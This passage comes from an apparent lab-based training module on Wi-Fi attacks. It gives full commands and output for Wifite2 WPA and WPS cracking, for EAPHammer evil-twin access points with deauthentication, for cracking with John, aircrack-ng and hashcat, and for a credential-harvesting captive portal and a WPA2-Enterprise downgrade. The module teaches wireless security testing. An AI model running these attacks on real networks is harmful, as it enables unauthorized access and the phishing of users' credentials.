| `--pmkid` | Force PMKID attack |
| `--wps-only` | Attack only WPS-enabled networks |
| `--no-wps` | Skip WPS and focus on WPA handshakes |
| `--crack` | Attempt cracking captured handshakes against a wordlist |


In this section, we'll demonstrate how to attack both a WPS-enabled network using PIN brute-forcing and a WPA network using handshake capture and cracking.

---

## 1. Attacking WPA2 network 

To target a WPA2 Wi-Fi network using Wifite2, we first execute `wifite.py` using python3 to launch the tool. Once Wifite2 starts, it prompts us to select a wireless interface.  We select `option 1` to choose the first interface `wlan0`.

```shell
python3 Wifite.py 
   .               .    
 .´  ·  .     .  ·  `.  wifite 2.2.5
 :  :  :  (¯)  :  :  :  automated wireless auditor
 `.  ·  ` /¯\ ´  ·  .´  https://github.com/derv82/wifite2
   `     /¯¯¯\     ´    

 [!] Warning: Recommended app hcxpcaptool was not found. install @ https://github.com/ZerBea/hcxtools
 [!] Conflicting processes: avahi-daemon (PID 185), wpa_supplicant (PID 201), avahi-daemon (PID 205), NetworkManager (PID 220)
 [!] If you have problems: kill -9 PID or re-run wifite with --kill)

    Interface   PHY   Driver              Chipset                               
-----------------------------------------------------------------------
 1. wlan0       phy1  mac80211_hwsim      HTB Chipset of 802.11 radio(s) for mac80211
 2. wlan1       phy2  mac80211_hwsim      HTB Chipset of 802.11 radio(s) for mac80211

 [+] Select wireless interface (1-2): 1
```

Once selected, Wifite2 will enable monitor mode on the interface automatically. If monitor mode is already active, the tool skips this step and immediately begins scanning for access points and connected clients. 

```shell
 [+] Using wlan0mon already in monitor mode                                                               

   NUM                      ESSID   CH  ENCR  POWER  WPS?  CLIENT                                         
   ---  -------------------------  ---  ----  -----  ----  ------
     1            HackTheBox-PSK     1   WPA   72db    no                                                 
     2                   HackMe2     1   WPA   72db    no                                                 
     3                    HackMe     1   WPA   72db   yes                                                 
     4                HackTheBox     1   WPA   72db    no                                                 
 [+] Scanning. Found 4 target(s), 0 client(s). Ctrl+C when ready      
```

In this case, we will target the `HackMe2`. We can press `Ctrl+C` to stop the scanning process, then enter `2` to select the network.

```shell
 [+] Using wlan0mon already in monitor mode                                                               

   NUM                      ESSID   CH  ENCR  POWER  WPS?  CLIENT                                         
   ---  -------------------------  ---  ----  -----  ----  ------
     1            HackTheBox-PSK     1   WPA   72db    no                                                 
     2                   HackMe2     1   WPA   72db    no                                                 
     3                    HackMe     1   WPA   72db   yes    1                                            
     4                HackTheBox     1   WPA   72db    no                                                 
 [+] select target(s) (1-4) separated by commas, dashes or all: 2                                         
```

A message is then displayed, confirming that the attack sequence is about to begin. True to its automated design, Wifite2 not only performs the deauthentication attack but also attempts to crack the captured handshake on our behalf.

```shell
 [+] (1/1) Starting attacks against 52:CD:8C:79:AD:87 (HackMe2)
 [!] Skipping PMKID attack, missing required tools: hcxpcaptool
 [+] HackMe2 (72db) WPA Handshake capture: Discovered new client: 02:00:00:00:05:00                       
 [+] HackMe2 (71db) WPA Handshake capture: Captured handshake                                             
 [+] saving copy of handshake to hs/handshake_HackMe2_52-CD-8C-79-AD-87_2025-11-13T16-15-23.cap saved

 [+] analysis of captured handshake file:
 [+]   tshark: .cap file contains a valid handshake for 52:cd:8c:79:ad:87
 [!]    pyrit: .cap file does not contain a valid handshake
 [!] aircrack: .cap file does not contain a valid handshake

 [+] Cracking WPA Handshake: Running aircrack-ng with wordlist-top4800-probable.txt wordlist
 [+] Cracking WPA Handshake: 99.67% ETA: 0s @ 4999.7kps (current key: scofield)                           
 [+] Cracked WPA Handshake PSK: <SNIP>

 [+]   Access Point Name: HackMe2
 [+]  Access Point BSSID: 52:CD:8C:79:AD:87
 [+]          Encryption: WPA
 [+]      Handshake File: hs/handshake_HackMe2_52-CD-8C-79-AD-87_2025-11-13T16-15-23.cap
 [+]      PSK (password): <SNIP>
 [+] saved crack result to cracked.txt (2 total)
 [+] Finished attacking 1 target(s), exiting
```

In addition to handshake capture, Wifite2 also attempts a `PMKID attack`. In our case, it skipped this step because [hcxpcaptool](https://github.com/ZerBea/hcxtools) was not installed.

---

## 2. Attacking WPS network

Wifite2 uses `Reaver` under the hood for WPS attacks, including Pixie Dust and PIN brute-force. To begin, we need to place our wireless interface into monitor mode using the `iw` utility.


```shell
sudo iw dev wlan0 interface add mon0 type monitor
sudo ifconfig mon0 up
```

<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> <b>Note:</b> Enabling monitor mode with airmon-ng may cause reaver to malfunction.
</div>
<br>

Once monitor mode is enabled, we can launch Wifite2. Since the `mon0` interface is already in monitor mode, it will skip the setup prompt and start scanning immediately.

```shell
python3 Wifite.py 
   .               .    
 .´  ·  .     .  ·  `.  wifite 2.2.5
 :  :  :  (¯)  :  :  :  automated wireless auditor
 `.  ·  ` /¯\ ´  ·  .´  https://github.com/derv82/wifite2
   `     /¯¯¯\     ´    

 [!] Warning: Recommended app hcxpcaptool was not found. install @ https://github.com/ZerBea/hcxtools
 [!] Conflicting processes: avahi-daemon (PID 185), wpa_supplicant (PID 201), avahi-daemon (PID 203), NetworkManager (PID 216)
 [!] If you have problems: kill -9 PID or re-run wifite with --kill)

 [+] Using mon0 already in monitor mode                                                                   

   NUM                      ESSID   CH  ENCR  POWER  WPS?  CLIENT                                         
   ---  -------------------------  ---  ----  -----  ----  ------
     1                   HackMe2     1   WPA   72db    no    1                                            
     2                    HackMe     1   WPA   72db   yes                                                 
     3            HackTheBox-PSK     1   WPA   72db    no    1                                            
     4                HackTheBox     1   WPA   72db    no    1 
```

In this case, we see only one Wi-Fi network with WPS enabled (`HackMe`), so we will target it. We press `Ctrl+C` to stop the scanning process, then enter `2` to select the network.

```shell
 [+] Using mon0 already in monitor mode                                                                   

   NUM                      ESSID   CH  ENCR  POWER  WPS?  CLIENT                                         
   ---  -------------------------  ---  ----  -----  ----  ------
     1                   HackMe2     1   WPA   72db    no    1                                            
     2                    HackMe     1   WPA   72db   yes                                                 
     3            HackTheBox-PSK     1   WPA   72db    no    1                                            
     4                HackTheBox     1   WPA   72db    no    1                                            
 [+] select target(s) (1-4) separated by commas, dashes or all: 2 
```
 
A message is then displayed, confirming that the attack sequence is about to begin. It first attempts the [Pixie Dust](https://www.examcollection.com/blog/the-persistence-of-pixie-dust-hacking-wps-through-forgotten-protocols/) attack, and if that fails, it automatically starts a `PIN brute-force` attack.

```shell
 [+] (1/1) Starting attacks against 00:23:F8:45:19:3F (HackMe)
 [+] HackMe (72db) WPS Pixie-Dust: [4m55s] Failed: Reaver says "WPS pin not found"                        
 [+] HackMe (72db) WPS PIN Attack: [3s PINs:1] Cracked WPS PIN: <SNIP> PSK: 1qaz2xyz                    
 [+]        ESSID: HackMe
 [+]        BSSID: 00:23:F8:45:19:3F
 [+]   Encryption: WPA (WPS)
 [+]      WPS PIN: <SNIP>
 [+] PSK/Password: <SNIP>
 [+] saved crack result to cracked.txt (1 total)
 [+] Finished attacking 1 target(s), exiting
```

As seen from the output above, it successfully cracks the WPS PIN and automatically provides the PSK.

---

## Moving On

Next, we'll shift gears to explore automated Evil Twin attack tools, which focus less on brute-force cracking and more on rogue access point and phishing-style attacks for credential harvesting.


# EAPHammer

---

[EAPHammer](https://github.com/s0lst1c3/eaphammer) is a powerful toolkit for launching Evil Twin attacks against both WPA2-PSK and WPA2-Enterprise wireless networks. Designed with speed and simplicity in mind, it allows us to spin up rogue access points, impersonate legitimate networks, and capture credentials with just a few commands.

![ASCII art "EvilAP" with version 1.14.1, codename Final Frontier, author @s0lst1c3, and a humorous tagline about fast travel in Bethesda games.](images/module-298-049.png)

Beyond Evil Twin attacks, EAPHammer offers a robust set of features for wireless exploitation, including:

- Steal RADIUS credentials from WPA-EAP and WPA2-EAP networks.
- Perform hostile portal attacks to steal AD creds and perform indirect wireless pivots
- Perform captive portal attacks
- Built-in Responder integration
- Support for Open networks and WPA-EAP/WPA2-EAP
- No manual configuration necessary for most attacks.
- Leverages latest version of hostapd (2.8)
- Support for evil twin and karma attacks
- Generate timed Powershell payloads for indirect wireless pivots
- Integrated HTTP server for Hostile Portal attacks
- Support for SSID cloaking
- Fast and automated PMKID attacks against PSK networks using hcxtools
- Password spraying across multiple usernames against a single ESSID

You can run `eaphammer` with the `-h` flag to explore all available options and usage examples.

```shell
./eaphammer -h

                     .__                                         
  ____ _____  ______ |  |__ _____    _____   _____   ___________ 
_/ __ \\__  \ \____ \|  |  \\__  \  /     \ /     \_/ __ \_  __ \
\  ___/ / __ \|  |_> >   Y  \/ __ \|  Y Y  \  Y Y  \  ___/|  | \/
 \___  >____  /   __/|___|  (____  /__|_|  /__|_|  /\___  >__|   
     \/     \/|__|        \/     \/      \/      \/     \/       


                        Now with more fast travel than a next-gen Bethesda game. >:D

                             Version:  1.14.0
                            Codename:  Final Frontier
                              Author:  @s0lst1c3
                             Contact:  gabriel<<at>>transmitengage.com

    
usage: eaphammer [-h] [--cert-wizard [{create,import,interactive,list,dh}] | --list-templates | --create-template | --delete-template |
                 --bootstrap | --creds | --pmkid | --eap-spray | --hostile-portal | --captive-portal-server-only | --captive-portal]
                 [--debug] [--lhost LHOST] [-i INTERFACE] [-e ESSID] [-b BSSID] [-c CHANNEL] [--hw-mode HW_MODE]
                 [--cloaking {none,full,zeroes}] [--auth {open,wpa-psk,wpa-eap,owe,owe-transition,owe-psk}] [--pmf {disable,enable,require}]
                 [--karma] [--essid-stripping {\r,\n,\t,\x20}] [--mac-whitelist MAC_WHITELIST] [--mac-blacklist MAC_BLACKLIST]
                 [--ssid-whitelist SSID_WHITELIST] [--ssid-blacklist SSID_BLACKLIST] [--loud] [--known-beacons]
                 [--known-ssids-file KNOWN_SSIDS_FILE] [--known-ssids KNOWN_SSIDS [KNOWN_SSIDS ...]] [--channel-width MGhz]
                 [--wpa-passphrase WPA_PASSPHRASE] [--capture-wpa-handshakes {yes,no}] [--psk-capture-file PSK_CAPTURE_FILE]
                 [--auth-alg {shared,open,both}] [--wpa-version {1,2}] [--transition-bssid OWE_TRANSITION_BSSID]
                 [--transition-ssid OWE_TRANSITION_SSID] [--autocrack] [--negotiate {balanced,speed,weakest,gtc-downgrade,manual}]
                 [--remote-cracking-rig server:port] [--wordlist WORDLIST] [--name NAME] [--description DESCRIPTION] [--author AUTHOR]
                 [--add-download-form] [--dl-form-message DL_FORM_MESSAGE] [--lport LPORT] [--payload PAYLOAD]
                 [--portal-template PORTAL_USER_TEMPLATE] [--pivot] [-I iface_n [iface_n ...]] [--user-list USER_LIST] [--password PASSWORD]
```

For detailed usage instructions on each of these attacks, refer to the [EAPHammer Wiki](https://github.com/s0lst1c3/eaphammer/wiki). In this section, we will walk through three practical attacks.

1. `Attacking WPA-2 Personal with EAPHammer`
2. `Custom Captive Portals with EAPHammer`
3. `Attacking WPA-2 Enterprise with EAPHammer`

---

## 1. Attacking WPA-2 Personal with EAPHammer

To begin setting up the Evil Twin, we first need to gather key details about the target access point. Namely, its channel number, authentication type, and SSID. We can use the `airodump-ng` tool to collect this information.


```shell
sudo airodump-ng wlan0mon

 CH 13 ][ Elapsed: 1 min ]

 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID
                       
 9C:9A:03:39:BD:7A  -28      867        8    0   1  130   WPA  TKIP   PSK  HTB-WPA    

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 9C:9C:03:39:BD:7A  02:00:00:00:06:00  -29    0 - 1      0        4         HTB-WPA     
```

From the output above, we can see that the target is `HTB-WPA`, which is using WPA authentication., we can proceed with the attack. This attack would run in three phases:

- `Deploy a rogue access point using EAPHammer` 
- `Deauthenticate the client from the legitimate AP`  
- `When the client attempts to reconnect, it will associate with the rogue AP, enabling us to capture the WPA2 handshake`

We want our impostor AP to mimic the target closely, so we select the same `ESSID`. While not shown below, EAPHammer also allows use to specify the BSSID, meaning we could try and spoof a similar MAC address as well.

```shell
sudo /opt/eaphammer/eaphammer -i wlan1 --channel 1 --auth wpa-psk --essid HTB-WPA
                     .__                                         
  ____ _____  ______ |  |__ _____    _____   _____   ___________ 
_/ __ \\__  \ \____ \|  |  \\__  \  /     \ /     \_/ __ \_  __ \
\  ___/ / __ \|  |_> >   Y  \/ __ \|  Y Y  \  Y Y  \  ___/|  | \/
 \___  >____  /   __/|___|  (____  /__|_|  /__|_|  /\___  >__|   
     \/     \/|__|        \/     \/      \/      \/     \/       

                        Now with more fast travel than a next-gen Bethesda game. >:D

                             Version:  1.14.0
                            Codename:  Final Frontier
                              Author:  @s0lst1c3
                             Contact:  gabriel<<at>>transmitengage.com

[*] WPA handshakes will be saved to /opt/eaphammer/loot/wpa_handshake_capture-2025-10-21-12-02-05-9dWoBd1tg31cS13oFqrI4OkGKdJhr9Xa.hccapx

[hostapd] AP starting...

Configuration file: /opt/eaphammer/tmp/hostapd-2025-10-21-12-02-05-47fHiQ7pGMO5CCFQnF1hDL49wHjXv4MA.conf
rfkill: Cannot open RFKILL control device
wlan1: interface state UNINITIALIZED->COUNTRY_UPDATE
Using interface wlan1 with hwaddr 00:11:22:33:44:00 and ssid "HTB-WPA"
random: Only 16/20 bytes of strong random data available
random: Not enough entropy pool available for secure operations
WPA: Not enough entropy in random pool for secure operations - update keys later when the first station connects
wlan1: interface state COUNTRY_UPDATE->ENABLED
wlan1: AP-ENABLED .
```

Once we have EAPHammer up and running, we can move on to deauthenticating the client. Occasionally, `aireplay-ng` will complain that the monitor mode interface is not on the right channel, so we will configure it explicitly to use channel 1. Then, we're ready to proceed. 

```shell
sudo iwconfig wlan0mon channel 1
sudo aireplay-ng --deauth 10 -a  9C:9A:03:39:BD:7A wlan0mon -c 02:00:00:00:06:00

12:19:33  Waiting for beacon frame (BSSID: 9C:9A:03:39:BD:7A) on channel 1
12:19:33  Sending 64 directed DeAuth (code 7). STMAC: [02:00:00:00:06:00] [ 0| 0 ACKs]
12:19:34  Sending 64 directed DeAuth (code 7). STMAC: [02:00:00:00:06:00] [ 0| 0 ACKs]
12:19:34  Sending 64 directed DeAuth (code 7). STMAC: [02:00:00:00:06:00] [ 0| 0 ACKs]
12:19:35  Sending 64 directed DeAuth (code 7). STMAC: [02:00:00:00:06:00] [ 0| 0 ACKs]
12:19:36  Sending 64 directed DeAuth (code 7). STMAC: [02:00:00:00:06:00] [ 0| 0 ACKs]
12:19:36  Sending 64 directed DeAuth (code 7). STMAC: [02:00:00:00:06:00] [ 0| 0 ACKs]
12:19:37  Sending 64 directed DeAuth (code 7). STMAC: [02:00:00:00:06:00] [ 0| 0 ACKs]
12:19:37  Sending 64 directed DeAuth (code 7). STMAC: [02:00:00:00:06:00] [ 0| 0 ACKs]
12:19:38  Sending 64 directed DeAuth (code 7). STMAC: [02:00:00:00:06:00] [ 0| 0 ACKs]
12:19:38  Sending 64 directed DeAuth (code 7). STMAC: [02:00:00:00:06:00] [ 0| 0 ACKs]
```

Next, we can observe our EAPhammer terminal as the handshake is captured.

```shell
sudo /opt/eaphammer/eaphammer -i wlan1 --channel 1 --auth wpa-psk --essid HTB-WPA

wlan1: STA 02:00:00:00:06:00 IEEE 802.11: authenticated
wlan1: STA 02:00:00:00:06:00 IEEE 802.11: associated (aid 1)
[EAPHAMMER] Captured a WPA/2 handshake from: 02:00:00:00:06:00
wlan1: AP-STA-POSSIBLE-PSK-MISMATCH 02:00:00:00:06:00
[EAPHAMMER] Captured a WPA/2 handshake from: 02:00:00:00:06:00
wlan1: AP-STA-POSSIBLE-PSK-MISMATCH 02:00:00:00:06:00
[EAPHAMMER] Captured a WPA/2 handshake from: 02:00:00:00:06:00
wlan1: AP-STA-POSSIBLE-PSK-MISMATCH 02:00:00:00:06:00
[EAPHAMMER] Captured a WPA/2 handshake from: 02:00:00:00:06:00
wlan1: AP-STA-POSSIBLE-PSK-MISMATCH 02:00:00:00:06:00
wlan1: STA 02:00:00:00:06:00 IEEE 802.11: deauthenticated due to local deauth request
wlan1: STA 02:00:00:00:06:00 IEEE 802.11: authenticated
wlan1: STA 02:00:00:00:06:00 IEEE 802.11: associated (aid 1)
```

As we can see, EAPHammer confirms that the handshake has been successfully captured and saved into an `.hccapx` file under `/opt/eaphammer/loot/` directory. Next, we can perform offline password cracking to obtain the cleartext password using one of the following tools:

- `John the Ripper`
- `Aircrack`
- `Hashcat`

#### Cracking the PSK with John the Ripper

John The Ripper is fairly simple, we pass the handshake file to `hccapx2john` and it will create hash file then crack it using wordlist as shown below.

```shell
sudo hccapx2john /opt/eaphammer/loot/wpa_handshake_capture-2025-10-21-20-52-58-wWZgvD1UdGZG0WoycSq8yyPAwXVvFk4k.hccapx > john_hash 
```

Subsequently, we can choose a wordlist and begin the cracking process.

```shell
john john_hash --wordlist=rockyou.txt 

Warning: detected hash type "wpapsk", but the string is also recognized as "wpapsk-pmk"
Use the "--format=wpapsk-pmk" option to force loading these as that type instead
Using default input encoding: UTF-8
Loaded 792 password hashes with no different salts (wpapsk, WPA/WPA2/PMF/PMKID PSK [PBKDF2-SHA1 256/256 AVX2 8x])
Will run 2 OpenMP threads
Note: Minimum length forced to 8 by format
Press 'q' or Ctrl-C to abort, almost any other key for status
[REDACTED]      (HTB-WPA)     
```

#### Cracking the PSK with Aicrack-ng

Alternatively, if we wanted to use Aircrack-ng, we would use [hcxtools](https://github.com/ZerBea/hcxtools) to convert the handshake to the `.cap` format. More specifically, once installed, we can navigate to `hcxtools/usefulscripts` and find `bulk_convert_hccapx2pcap.sh`. This script takes a folder as input and converts the captured handshake file to a `.cap` file. Later, we can use Hashcat to crack it.


```shell
cd /opt/hcxtools/usefulscripts
./bulk_convert_hccapx2pcap.sh /opt/eaphammer/loot .

Processing file: /opt/eaphammer/loot/wpa_handshake_capture-2025-10-21-20-52-58-wWZgvD1UdGZG0WoycSq8yyPAwXVvFk4k.hccapx
EAPOLs written to capfile(s): 9 (0 skipped)
```

Now that we have converted the handshake from `.hccapx` to `.cap` format, we can use Aircrack-ng to attempt password recovery. Additionally, Aircrack-ng allows us to verify the integrity and validity of the captured handshake before initiating the cracking process.

```shell
sudo aircrack-ng wpa_handshake_capture-2025-10-21-20-52-58-wWZgvD1UdGZG0WoycSq8yyPAwXVvFk4k.cap 

Reading packets, please wait...
Opening wpa_handshake_capture-2025-10-21-20-52-58-wWZgvD1UdGZG0WoycSq8yyPAwXVvFk4k.cap
Read 27 packets.

   #  BSSID              ESSID                     Encryption

   1  00:11:22:33:44:00  HTB-WPA                   WPA (1 handshake)
```

Once we've confirmed the handshake is valid, we can proceed with the cracking attempt.

```shell
sudo aircrack-ng -w /opt/rockyou.txt -b 00:11:22:33:44:00  wpa_handshake_capture-2025-10-21-20-52-58-wWZgvD1UdGZG0WoycSq8yyPAwXVvFk4k.cap

Reading packets, please wait...
Opening wpa_handshake_capture-2025-10-21-20-52-58-wWZgvD1UdGZG0WoycSq8yyPAwXVvFk4k.cap
Read 27 packets.

1 potential targets



                               Aircrack-ng 1.6 

      [00:00:13] 33493/14344394 keys tested (2552.70 k/s) 

      Time left: 1 hour, 33 minutes, 26 seconds                  0.23%

                          KEY FOUND! [ REDACTED ]


      Master Key     : 45 E0 CC 31 E4 3B 1A 7C FF 95 26 EF 99 26 DE 6B 
                       66 21 DF 3D AE 37 27 CB 05 19 78 9B 2E C9 B7 6C 

      Transient Key  : 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 
                       00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 
                       00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 
                       00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 

      EAPOL HMAC     : CC 49 33 73 4B FC F0 33 F2 A2 64 AB 12 0C 71 1D 

```

#### Cracking the PSK with Hashcat

To crack the pre-shared key (PSK) using Hashcat, we first need to convert the `.cap` file to the `.22000` format, which is compatible with Hashcat's WPA cracking mode.

```shell
sudo hcxpcapngtool -o output.22000 wpa_handshake_capture-2025-10-21-19-57-02-pqGziie2pjW5gn4N2hlsI8pb5fES7oJX.cap 
```

Once converted, we can begin the cracking process using a chosen wordlist.

```shell
hashcat -m 22000 output.22000 /opt/rockyou.txt 
```

With enough time and the right wordlist, this process will ultimately reveal the recovered password. Using Hashcat, we can improve the likelihood of recovering a correct password by applying masks, combinator attacks, hybrid approaches, and rule-based attack as shown in [Wi-Fi Password Cracking Techniques](https://academy.hackthebox.com/module/details/312) module.

---

## 2. Custom Captive Portals with EAPHammer

EAPHammer can also deploy custom captive portals designed to capture user credentials through a rogue Wi-Fi access point. To create your own custom captive portal, you can use any web template that includes HTML, CSS, and JavaScript. 

The template file needs to begin with the `{% block body %}` directive, end with `{% endblock %}`, and be saved to the location: `eaphammer/core/wskeyloggerd/templates/user_defined/login/body.html`.

```shell
cat /opt/eaphammer/core/wskeyloggerd/templates/user_defined/login/body.html

{% block body %}
<!-- place all <body> content here -->
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>Login</title>
</head>
<body style="

...SNIP...

        <input type="submit" value="Submit" style="
            padding: 10px;
            background-color: #4CAF50;
            color: white;
            border: none;
            border-radius: 5px;
            cursor: pointer;
            font-size: 16px;
            transition: background-color 0.3s;
        " onmouseover="this.style.backgroundColor='#45a049'" onmouseout="this.style.backgroundColor='#4CAF50'">
    </form>

</body>
</html>


{% endblock %}
```

After configuring an appropriate captive portal page, we can launch EAPHammer with the `--captive-portal` and `--lhost` options. In turn, this will execute `dnsmasq` to automatically handle the DNS and DHCP services for us.

```shell
sudo ./eaphammer -i wlan0 --channel 1 --auth wpa-psk --essid HTB-WPA --captive-portal --lhost 192.168.1.1

                     .__                                         
  ____ _____  ______ |  |__ _____    _____   _____   ___________ 
_/ __ \\__  \ \____ \|  |  \\__  \  /     \ /     \_/ __ \_  __ \
\  ___/ / __ \|  |_> >   Y  \/ __ \|  Y Y  \  Y Y  \  ___/|  | \/
 \___  >____  /   __/|___|  (____  /__|_|  /__|_|  /\___  >__|   
     \/     \/|__|        \/     \/      \/      \/     \/       


                        Now with more fast travel than a next-gen Bethesda game. >:D

                             Version:  1.14.0
                            Codename:  Final Frontier
                              Author:  @s0lst1c3
                             Contact:  gabriel<<at>>transmitengage.com


[*] WPA handshakes will be saved to /opt/eaphammer/loot/wpa_handshake_capture-2025-10-21-13-13-01-5CZY8PtMOd0DEG1muqAqPkw8e6twwcvV.hccapx
Configuration file: /opt/eaphammer/tmp/hostapd-2025-10-21-13-13-01-NiblpxYx1vtjPFxDJApwBARnOa6NEJ0h.conf

Press enter to quit...

[*] Login(): Redirecting to: http://192.168.1.1:80/login?orig_url=http%3A%2F%2F192.168.1.1%2F
[*] user_template is login
[*] Rendering login.html template
[*] New user detected, generating "view_state" cookie
[*] Crafting response using rendered template
[*] Setting view_state cookie to d5f816c4d28fd66195ffd14d84839ce1
[*] Returning crafted response
The client is using an unsupported version of the Socket.IO or Engine.IO protocols (further occurrences of this error will be logged with level INFO)
[*] Login(): Redirecting to: http://192.168.1.1:80/login?orig_url=http%3A%2F%2F192.168.1.1%2Ffavicon.ico
[*] user_template is login
[*] Rendering login.html template
[*] Existing user detected, using existing "view_state" cookie
[*] Crafting response using rendered template
[*] Returning crafted response
```

Once the captive portal is deployed, connected clients that attempt to browse the internet will be redirected to the fake captive portal.

![HTB Portal login page with username and password fields and a Submit button, featuring Hack The Box branding.](images/module-298-051.png)

Consequently, any credentials submitted on the login page will be captured and displayed in the console output.

![Terminal output showing intercepted login with caught username "testuser" and password "testpass".](images/module-298-050.png)

In a similar fashion, an [Opportunistic Wireless Encryption (OWE)](https://en.wikipedia.org/wiki/Opportunistic_Wireless_Encryption) captive portal can deployed using the appropriate command for OWE-based access points. 

```shell
sudo ./eaphammer -i wlan0 --auth owe --essid HTB-OWE --captive-portal
```

EAPHammer also supports `OWE Transition Mode`, which lets the rogue AP handle both encrypted and legacy open connections. Essentially, OWE-capable clients get encrypted sessions while older clients can still join.

```shell
sudo ./eaphammer -i wlan0 --auth owe-transition --essid HTB-OWE --captive-portal
```


<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> <b>Note:</b> After launching the captive portal during the exercise, please allow up to one minute for simulated user credential input to appear. This delay is intentional.
</div>
<br>

Next, we'll demonstrate how to attack WPA2-Enterprise using EAPHammer.

---

## 3. Attacking WPA-2 Enterprise with EAPHammer

When dealing with WPA2-Enterprise networks, capturing a traditional WPA2 handshake for offline cracking isn't possible. Unlike WPA2-Personal, these networks don't rely on a static pre-shared key or the standard four-way handshake. Instead, authentication is handled through 802.1X and various EAP methods, which prevent direct extraction of credentials. To work around this, we can launch an Evil Twin attack to capture EAP-based authentication exchanges and then attempt to crack those credentials.

Assume we have identified the following access point.

```shell
sudo airodump-ng wlan0mon -c 1

CH  1 ][ Elapsed: 1 min ][ 2025-10-22 11:07 ]

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID
 54:8C:A0:E8:DF:B1  -28 100      852        0    0   1   54   WPA2 CCMP   MGT  HTB-Corp

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes
 
 (not associated)   22:10:79:3D:F8:CA  -29    0 - 1      0        1
 (not associated)   02:00:00:00:03:00  -49    0 - 1      0        1
 54:8C:A0:E8:DF:B1   02:00:00:00:06:00  -49    0 - 1      0       11
```


Since WPA2-Enterprise authentication servers use RADIUS, our Evil Twin will need to have a certificate. Fortunately, the EAPHammer certificate wizard makes this seamless. We can launch it using the `--cert-wizard` option. 

```shell
sudo /opt/eaphammer/eaphammer --cert-wizard

                     .__                                         
  ____ _____  ______ |  |__ _____    _____   _____   ___________ 
_/ __ \\__  \ \____ \|  |  \\__  \  /     \ /     \_/ __ \_  __ \
\  ___/ / __ \|  |_> >   Y  \/ __ \|  Y Y  \  Y Y  \  ___/|  | \/
 \___  >____  /   __/|___|  (____  /__|_|  /__|_|  /\___  >__|   
     \/     \/|__|        \/     \/      \/      \/     \/       


                        Now with more fast travel than a next-gen Bethesda game. >:D

                             Version:  1.14.0
                            Codename:  Final Frontier
                              Author:  @s0lst1c3
                             Contact:  gabriel<<at>>transmitengage.com

    
[?] Am I root?
[*] Checking for rootness...
[*] I AM ROOOOOOOOOOOOT
[*] Root privs confirmed! 8D
[*] Please enter two letter country code for certs (i.e. US, FR)
: US
[*] Please enter state or province for certs (i.e. Ontario, New Jersey)
: California
[*] Please enter locale for certs (i.e. London, Hong Kong)
: San Francisco
[*] Please enter organization for certs (i.e. Evil Corp)
: HTB
[*] Please enter org unit for certs (i.e. Hooman Resource Says)
: HTB
[*] Please enter email for certs (i.e. cyberz@h4x0r.lulz)
: admin@htb.com
[*] Please enter common name (CN) for certs.
: HTB
[CW] Creating CA cert and key pair...
[CW] Complete!
[CW] Writing CA cert and key pair to disk...
[CW] New CA cert and private key written to: /opt/eaphammer/certs/ca/HTB.pem
[CW] Complete!
[CW] Creating server private key...
[CW] Complete!
[CW] Using server private key to create CSR...
[CW] Complete!
[CW] Creating server cert using CSR and signing it with CA key...
[CW] Complete!
[CW] Writing server cert and key pair to disk...
[CW] Complete!
[CW] Activating full certificate chain...
[CW] Complete!
```

<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> When accurate impersonation of a target access point is necessary, deauthenticating a client can prompt a new association, allowing us to inspect the AP's certificate details in Wireshark. This information can help us more precisely replicate the AP's configuration.
</div>
<br>

Once we've generated our certificate chain, we are free to launch the Evil Twin with EAPHammer. This time, we will use the EAP authentication type and specify that we want to capture credentials.

```shell
sudo /opt/eaphammer/eaphammer --interface wlan1  --auth wpa-eap --negotiate weakest --essid HTB-Corp --creds
 
                     .__                                         
  ____ _____  ______ |  |__ _____    _____   _____   ___________ 
_/ __ \\__  \ \____ \|  |  \\__  \  /     \ /     \_/ __ \_  __ \
\  ___/ / __ \|  |_> >   Y  \/ __ \|  Y Y  \  Y Y  \  ___/|  | \/
 \___  >____  /   __/|___|  (____  /__|_|  /__|_|  /\___  >__|   
     \/     \/|__|        \/     \/      \/      \/     \/       


                        Now with more fast travel than a next-gen Bethesda game. >:D

                             Version:  1.14.0
                            Codename:  Final Frontier
                              Author:  @s0lst1c3
                             Contact:  gabriel<<at>>transmitengage.com


[*] WPA handshakes will be saved to /opt/eaphammer/loot/wpa_handshake_capture-2025-10-22-11-26-32-yhtKn9VQEDpcsvxf7MLD6qvSHjAmwxvA.hccapx

[hostapd] AP starting...

Configuration file: /opt/eaphammer/tmp/hostapd-2025-10-22-11-26-32-uXBpJLrW9IsgtH6Kiu1tsg0YgZccb9Qk.conf
rfkill: Cannot open RFKILL control device
wlan1: interface state UNINITIALIZED->COUNTRY_UPDATE
Using interface wlan1 with hwaddr 00:11:22:33:44:00 and ssid "HTB-Corp"
wlan1: interface state COUNTRY_UPDATE->ENABLED
wlan1: AP-ENABLED 
```

Now, all we need to do is deauthenticate the client and wait.

```shell
sudo aireplay-ng -0 3 -a 54:8C:A0:E8:DF:B1 wlan0mon

20:51:20  Waiting for beacon frame (BSSID: 54:8C:A0:E8:DF:B1) on channel 1
NB: this attack is more effective when targeting
a connected wireless client (-c <client's mac>).
20:51:20  Sending DeAuth (code 7) to broadcast -- BSSID: [54:8C:A0:E8:DF:B1]
20:51:21  Sending DeAuth (code 7) to broadcast -- BSSID: [54:8C:A0:E8:DF:B1]
20:51:21  Sending DeAuth (code 7) to broadcast -- BSSID: [54:8C:A0:E8:DF:B1]
```

Once the client connects, we can capture their credentials. EAPHammer initially attempts to downgrade to `GTC`, resulting in plaintext password retrieval. If the downgrade fails, it will revert to a more secure method such as `MSCHAP`. 

```shell
wlan1: STA 02:00:00:00:06:00 IEEE 802.11: authenticated
wlan1: STA 02:00:00:00:06:00 IEEE 802.11: associated (aid 1)
wlan1: CTRL-EVENT-EAP-STARTED 02:00:00:00:06:00
